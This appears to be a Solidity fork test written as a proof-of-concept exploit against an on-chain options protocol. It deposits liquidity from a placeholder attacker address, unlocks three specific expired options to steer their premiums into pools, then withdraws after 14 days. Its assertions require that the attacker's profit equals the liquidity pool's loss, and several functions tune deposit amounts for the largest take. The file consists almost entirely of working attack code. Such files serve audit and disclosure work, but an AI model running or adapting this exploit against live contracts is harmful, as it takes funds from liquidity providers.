// SPDX-License-Identifier: MIT
pragma solidity ^0.8.3;

interface Vm {
    function store(address target, bytes32 slot, bytes32 value) external;
    function prank(address) external;
    function startPrank(address) external;
    function stopPrank() external;
    function warp(uint256) external;
    function roll(uint256) external;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IOptionStorage {
    struct Option { uint8 state; address holder; uint256 strike; uint256 amount; uint256 lockedAmount; uint256 premium; uint256 expiration; address pair; uint8 optionType; }
    function getOption(uint256) external view returns (Option memory);
    function getOptionsCount() external view returns (uint256);
}

interface IOptionManager {
    function unlock(uint256 _optionId, uint256 _referenceId) external;
    function optionStorage() external view returns (address);
    function volatility() external view returns (address);
    function oracle() external view returns (address);
}

interface IPool {
    function poolBalance() external view returns (uint256);
    function lockedAmount() external view returns (uint256);
    function availableBalance() external view returns (uint256);
    function daysActiveLiquidity(uint256) external view returns (uint256);
    function getDaysActiveLiquidity(uint256) external returns (uint256);
    function getPremium(address) external view returns (uint256, bool);
    function premiumDayPool(uint256) external view returns (uint256, uint256, uint256);
    function liquidityProvider(address) external view returns (uint256, uint256, uint256, uint256, bool);
    function latestLiquidityEvent() external view returns (uint256);
}

interface ILPManager {
    function addLiquidity(address _provider, address _pool, uint256 _amount) external returns (uint256);
    function removeLiquidity(address _provider, address _pool, uint256 _amount) external;
    function poolExposure(address) external view returns (uint256);
    function token() external view returns (address);
    function balanceOf(address) external view returns (uint256);
    function premiumLockupDuration() external view returns (uint256);
}

contract OddzForkTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant USDC = 0xA7D7079b0FEaD91F3e65f86E8915Cb59c1a4C664;
    address constant LP = 0x6a165bA195D9d331b2A1C9648328d409aA599465;
    address constant OM = 0xcc57e143deE113B2d22f4b520BDFd2710E2B5C7E;
    address constant OS = 0xF33ab37aeE56250756795e96ea1BaaCD693f824c;
    address constant POOL1 = 0x968C496267214368ca654315473e207269094d2d;
    address constant POOL2 = 0x173CA11Fe27CA84F30A16528Ecd17781d3AaB987;
    address constant POOL3 = 0x24e2f34C2266A7A383175C27CF1452d83Ba7aBb9;
    address constant POOL4 = 0xb6Ff69c7446C3e5C85A54DCA2cD76ba559C70318;
    address constant ATTACKER = 0x000000000000000000000000000000000000bEEF;
    uint256 constant REF1125 = (uint256(1) << 64) + 806883;
    uint256 constant REF1126 = (uint256(1) << 64) + 805742;
    uint256 constant REF1127 = (uint256(2) << 64) + 202572;

    event log_named_uint(string key, uint value);
    event log_named_address(string key, address value);

    function balanceSlot(address who, uint256 slot) internal pure returns (bytes32) {
        return keccak256(abi.encode(who, slot));
    }

    function day0() internal view returns (uint256) { return (block.timestamp / 86400) * 86400; }

    function setUp() public {
        vm.store(USDC, balanceSlot(ATTACKER, 0), bytes32(uint256(2000e6)));
        vm.startPrank(ATTACKER);
        IERC20(USDC).approve(LP, type(uint256).max);
        vm.stopPrank();
        emit log_named_uint("block", block.number);
        emit log_named_uint("timestamp", block.timestamp);
        emit log_named_uint("day0", day0());
        emit log_named_uint("lp_usdc_before", IERC20(USDC).balanceOf(LP));
        emit log_named_uint("lp_ousd_supply", IERC20(LP).totalSupply());
        emit log_named_uint("lockup", ILPManager(LP).premiumLockupDuration());
        emit log_named_uint("opt_count", IOptionStorage(OS).getOptionsCount());
        emit log_named_uint("pool1_active", IPool(POOL1).daysActiveLiquidity(IPool(POOL1).latestLiquidityEvent()));
        emit log_named_uint("pool2_active", IPool(POOL2).daysActiveLiquidity(IPool(POOL2).latestLiquidityEvent()));
        emit log_named_uint("pool3_active", IPool(POOL3).daysActiveLiquidity(IPool(POOL3).latestLiquidityEvent()));
        emit log_named_uint("pool4_active", IPool(POOL4).daysActiveLiquidity(IPool(POOL4).latestLiquidityEvent()));
    }

    function _unlockAll() internal {
        IOptionManager(OM).unlock(1125, REF1125);
        IOptionManager(OM).unlock(1126, REF1126);
        IOptionManager(OM).unlock(1127, REF1127);
    }

    function test_original_100_pool1() public {
        uint256 d0 = day0();
        uint256 attackerBefore = IERC20(USDC).balanceOf(ATTACKER);
        uint256 lpBefore = IERC20(USDC).balanceOf(LP);
        vm.startPrank(ATTACKER);
        uint256 g0 = gasleft();
        ILPManager(LP).addLiquidity(ATTACKER, POOL1, 100e6);
        uint256 g1 = gasleft();
        _unlockAll();
        uint256 g2 = gasleft();
        vm.stopPrank();
        (uint256 c1,,) = IPool(POOL1).premiumDayPool(d0);
        (uint256 c2,,) = IPool(POOL2).premiumDayPool(d0);
        (uint256 c3,,) = IPool(POOL3).premiumDayPool(d0);
        (uint256 c4,,) = IPool(POOL4).premiumDayPool(d0);
        emit log_named_uint("pool1_premium", c1);
        emit log_named_uint("pool2_premium", c2);
        emit log_named_uint("pool3_premium", c3);
        emit log_named_uint("pool4_premium", c4);
        uint256 d14 = d0 + 14 days;
        vm.warp(d14);
        uint256 g3 = gasleft();
        IPool(POOL1).getDaysActiveLiquidity(d14);
        uint256 g4 = gasleft();
        vm.prank(ATTACKER);
        uint256 g5 = gasleft();
        ILPManager(LP).removeLiquidity(ATTACKER, POOL1, 100e6);
        uint256 g6 = gasleft();
        uint256 attackerAfter = IERC20(USDC).balanceOf(ATTACKER);
        emit log_named_uint("gas_add_pool1", g0 - g1);
        emit log_named_uint("gas_unlock3", g1 - g2);
        emit log_named_uint("gas_getDays_pool1", g3 - g4);
        emit log_named_uint("gas_remove_pool1", g5 - g6);
        emit log_named_uint("attacker_profit", attackerAfter - attackerBefore);
        emit log_named_uint("lp_loss", lpBefore - IERC20(USDC).balanceOf(LP));
        require(attackerAfter > attackerBefore, "no profit");
    }

    function test_unlock_only_premiums() public {
        uint256 d0 = day0();
        vm.prank(ATTACKER);
        _unlockAll();
        (uint256 c1,,) = IPool(POOL1).premiumDayPool(d0);
        (uint256 c2,,) = IPool(POOL2).premiumDayPool(d0);
        (uint256 c3,,) = IPool(POOL3).premiumDayPool(d0);
        (uint256 c4,,) = IPool(POOL4).premiumDayPool(d0);
        emit log_named_uint("p1", c1);
        emit log_named_uint("p2", c2);
        emit log_named_uint("p3", c3);
        emit log_named_uint("p4", c4);
        emit log_named_uint("sum", c1 + c2 + c3 + c4);
        // states now Expired (2)
        emit log_named_uint("opt1125_state", IOptionStorage(OS).getOption(1125).state);
        // repeat unlock must revert
        vm.prank(ATTACKER);
        (bool ok, ) = OM.call(abi.encodeWithSignature("unlock(uint256,uint256)", 1125, REF1125));
        emit log_named_uint("repeat_unlock_ok", ok ? 1 : 0);
        require(!ok, "repeat unlock should revert");
    }

    function test_immediate_withdraw_no_profit() public {
        uint256 d0 = day0();
        uint256 attackerBefore = IERC20(USDC).balanceOf(ATTACKER);
        vm.startPrank(ATTACKER);
        ILPManager(LP).addLiquidity(ATTACKER, POOL1, 100e6);
        _unlockAll();
        IPool(POOL1).getDaysActiveLiquidity(d0);
        ILPManager(LP).removeLiquidity(ATTACKER, POOL1, 100e6);
        vm.stopPrank();
        uint256 attackerAfter = IERC20(USDC).balanceOf(ATTACKER);
        emit log_named_uint("same_day_profit", attackerAfter - attackerBefore);
        (uint256 c1,,) = IPool(POOL1).premiumDayPool(d0);
        emit log_named_uint("premium_left_in_pool1", c1);
        require(attackerAfter <= attackerBefore, "same-day profit unexpected");
    }

    function test_opt_293_207_pool1_pool3() public {
        uint256 d0 = day0();
        uint256 attackerBefore = IERC20(USDC).balanceOf(ATTACKER);
        uint256 lpBefore = IERC20(USDC).balanceOf(LP);
        vm.startPrank(ATTACKER);
        uint256 g0 = gasleft();
        ILPManager(LP).addLiquidity(ATTACKER, POOL1, 293_310_000);
        uint256 g1 = gasleft();
        ILPManager(LP).addLiquidity(ATTACKER, POOL3, 206_690_000);
        uint256 g2 = gasleft();
        _unlockAll();
        uint256 g3 = gasleft();
        vm.stopPrank();
        uint256 g4 = gasleft();
        uint256 d14 = d0 + 14 days;
        vm.warp(d14);
        IPool(POOL1).getDaysActiveLiquidity(d14);
        uint256 g5 = gasleft();
        IPool(POOL3).getDaysActiveLiquidity(d14);
        uint256 g6 = gasleft();
        vm.startPrank(ATTACKER);
        uint256 g7 = gasleft();
        ILPManager(LP).removeLiquidity(ATTACKER, POOL1, 293_310_000);
        uint256 g8 = gasleft();
        ILPManager(LP).removeLiquidity(ATTACKER, POOL3, 206_690_000);
        uint256 g9 = gasleft();
        vm.stopPrank();
        emit log_named_uint("gas_add1", g0 - g1);
        emit log_named_uint("gas_add3", g1 - g2);
        emit log_named_uint("gas_unlock", g2 - g3);
        emit log_named_uint("gas_getDays1", g4 - g5);
        emit log_named_uint("gas_getDays3", g5 - g6);
        emit log_named_uint("gas_remove1", g7 - g8);
        emit log_named_uint("gas_remove3", g8 - g9);
        emit log_named_uint("profit", IERC20(USDC).balanceOf(ATTACKER) - attackerBefore);
        emit log_named_uint("lp_loss", lpBefore - IERC20(USDC).balanceOf(LP));
        require(IERC20(USDC).balanceOf(ATTACKER) > attackerBefore, "no profit");
    }

    function test_leaf_state_unchanged() public {
        emit log_named_uint("lp_usdc", IERC20(USDC).balanceOf(LP));
        emit log_named_uint("opt1125_state", IOptionStorage(OS).getOption(1125).state);
        emit log_named_uint("opt1126_state", IOptionStorage(OS).getOption(1126).state);
        emit log_named_uint("opt1127_state", IOptionStorage(OS).getOption(1127).state);
        emit log_named_uint("opt1125_premium", IOptionStorage(OS).getOption(1125).premium);
        emit log_named_uint("opt1126_premium", IOptionStorage(OS).getOption(1126).premium);
        emit log_named_uint("opt1127_premium", IOptionStorage(OS).getOption(1127).premium);
    }

    function test_opt_490_exact_recommended() public {
        uint256 d0 = day0();
        uint256 attackerBefore = IERC20(USDC).balanceOf(ATTACKER);
        uint256 lpBefore = IERC20(USDC).balanceOf(LP);
        vm.startPrank(ATTACKER);
        uint256 g0 = gasleft();
        ILPManager(LP).addLiquidity(ATTACKER, POOL1, 288_370_000);
        uint256 g1 = gasleft();
        ILPManager(LP).addLiquidity(ATTACKER, POOL3, 201_630_000);
        uint256 g2 = gasleft();
        _unlockAll();
        uint256 g3 = gasleft();
        vm.stopPrank();
        uint256 g4 = gasleft();
        uint256 d14 = d0 + 14 days;
        vm.warp(d14);
        IPool(POOL1).getDaysActiveLiquidity(d14);
        uint256 g5 = gasleft();
        IPool(POOL3).getDaysActiveLiquidity(d14);
        uint256 g6 = gasleft();
        vm.startPrank(ATTACKER);
        uint256 g7 = gasleft();
        ILPManager(LP).removeLiquidity(ATTACKER, POOL1, 288_370_000);
        uint256 g8 = gasleft();
        ILPManager(LP).removeLiquidity(ATTACKER, POOL3, 201_630_000);
        uint256 g9 = gasleft();
        vm.stopPrank();
        emit log_named_uint("gas_add1", g0 - g1);
        emit log_named_uint("gas_add3", g1 - g2);
        emit log_named_uint("gas_unlock", g2 - g3);
        emit log_named_uint("gas_getDays1", g4 - g5);
        emit log_named_uint("gas_getDays3", g5 - g6);
        emit log_named_uint("gas_remove1", g7 - g8);
        emit log_named_uint("gas_remove3", g8 - g9);
        emit log_named_uint("profit", IERC20(USDC).balanceOf(ATTACKER) - attackerBefore);
        emit log_named_uint("lp_loss", lpBefore - IERC20(USDC).balanceOf(LP));
        require(IERC20(USDC).balanceOf(ATTACKER) - attackerBefore == 16_847_154, "profit mismatch");
    }

    function test_pool2_pool4_base_math_no_cap() public {
        // Confirm single unlock attributes premium to all pools and pools 2/4 fail economic test
        _unlockAll();
        uint256 d0 = day0();
        (uint256 c2,,) = IPool(POOL2).premiumDayPool(d0);
        (uint256 c4,,) = IPool(POOL4).premiumDayPool(d0);
        emit log_named_uint("p2", c2);
        emit log_named_uint("p4", c4);
        // Even with 500 USDC deposit in pool2: share 500/(500+24693.700565)
        emit log_named_uint("p2_max_premium_500", (c2 * 500e6) / (500e6 + 24693700565));
        emit log_named_uint("p4_max_premium_500", (c4 * 500e6) / (500e6 + 403138076));
    }

    function test_recommended_496_3_exact() public {
        uint256 d0 = day0();
        uint256 attackerBefore = IERC20(USDC).balanceOf(ATTACKER);
        uint256 lpBefore = IERC20(USDC).balanceOf(LP);
        vm.startPrank(ATTACKER);
        ILPManager(LP).addLiquidity(ATTACKER, POOL1, 291_520_624);
        ILPManager(LP).addLiquidity(ATTACKER, POOL3, 204_779_376);
        _unlockAll();
        vm.stopPrank();
        uint256 d14 = d0 + 14 days;
        vm.warp(d14);
        IPool(POOL1).getDaysActiveLiquidity(d14);
        IPool(POOL3).getDaysActiveLiquidity(d14);
        vm.startPrank(ATTACKER);
        ILPManager(LP).removeLiquidity(ATTACKER, POOL1, 291_520_624);
        ILPManager(LP).removeLiquidity(ATTACKER, POOL3, 204_779_376);
        vm.stopPrank();
        uint256 profit = IERC20(USDC).balanceOf(ATTACKER) - attackerBefore;
        emit log_named_uint("recommended_profit", profit);
        emit log_named_uint("lp_loss", lpBefore - IERC20(USDC).balanceOf(LP));
        emit log_named_uint("attacker_usdc_after", IERC20(USDC).balanceOf(ATTACKER));
        emit log_named_uint("lp_usdc_after", IERC20(USDC).balanceOf(LP));
        require(profit == 16_868_385, "recommended profit mismatch");
        require(profit == lpBefore - IERC20(USDC).balanceOf(LP), "profit != lp loss");
    }
}
